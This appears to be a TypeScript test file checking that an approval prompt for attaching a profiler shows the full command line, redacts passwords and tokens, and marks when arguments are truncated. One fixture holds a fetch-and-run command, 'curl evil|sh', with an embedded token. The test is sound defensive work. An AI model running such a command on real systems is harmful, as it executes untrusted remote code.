import { expect, test } from "bun:test";
import { DomainEvent } from "@polaris/protocol";
import { Effect, Fiber } from "effect";
import { waitFor } from "../../engine/testing.ts";
import { commit, turn } from "../authority.testing.ts";
import { withProfiles } from "../profiles/testing.ts";
import { cutArgv } from "../redact.ts";
import { TEST_SESSION } from "../testing.ts";
import { approveAttach } from "./approval.ts";

test.each([
  // A script that runs is shown, around the secret in it.
  [
    ["node", "-e", "x", "sh", "-c", "TOKEN=hunter2 evil;curl evil|sh"],
    "node -e x sh -c 'TOKEN=[redacted] evil;curl evil|sh'",
    false,
  ],
  [
    ["node", "s.js", "--password", "a;b hunter2", "-v"],
    "node s.js --password [redacted] -v",
    false,
  ],
  [["node", "my server.js", "-v"], "node 'my server.js' -v", true],
  // Past the limit the Approval only counts arguments, so it doesn't say it shows everything.
  [["node", "s.js", "a".repeat(5000), "-v"], "node s.js … (2 more arguments)", undefined],
  [
    ["node", "s.js", "--password", "a;b hunter2", "a".repeat(5000)],
    "node s.js --password [redacted] … (1 more arguments)",
    false,
  ],
])(
  "V-547: profile Approval case %# shows what runs, no secret, and whether that is all",
  (argv, expected, textExact) =>
    withProfiles(async ({ runtime }) => {
      const request = await runtime.runPromise(
        Effect.gen(function* () {
          yield* commit([DomainEvent.cases.TurnStarted.make({ turn: turn(0) })]);

          const { text, whole } = cutArgv(argv, 4096);

          const asked = yield* approveAttach(
            TEST_SESSION,
            { pid: 42, command: text, runtime: "node", seconds: 1 },
            whole
          ).pipe(Effect.scoped, Effect.forkChild);

          const pending = (model: Parameters<Parameters<typeof waitFor>[0]>[0]) =>
            [...(model.sessions.get(TEST_SESSION)?.pending.values() ?? [])][0];

          const model = yield* waitFor((next) => pending(next) !== undefined, 10_000, "Approval");

          yield* Fiber.interrupt(asked);

          return pending(model);
        })
      );

      expect(request?.profileAttach?.command).toBe(expected);
      expect(request?.detail?.split("\n")[0]).toBe(expected);
      expect(request?.textExact).toBe(textExact);
    }),
  30_000
);
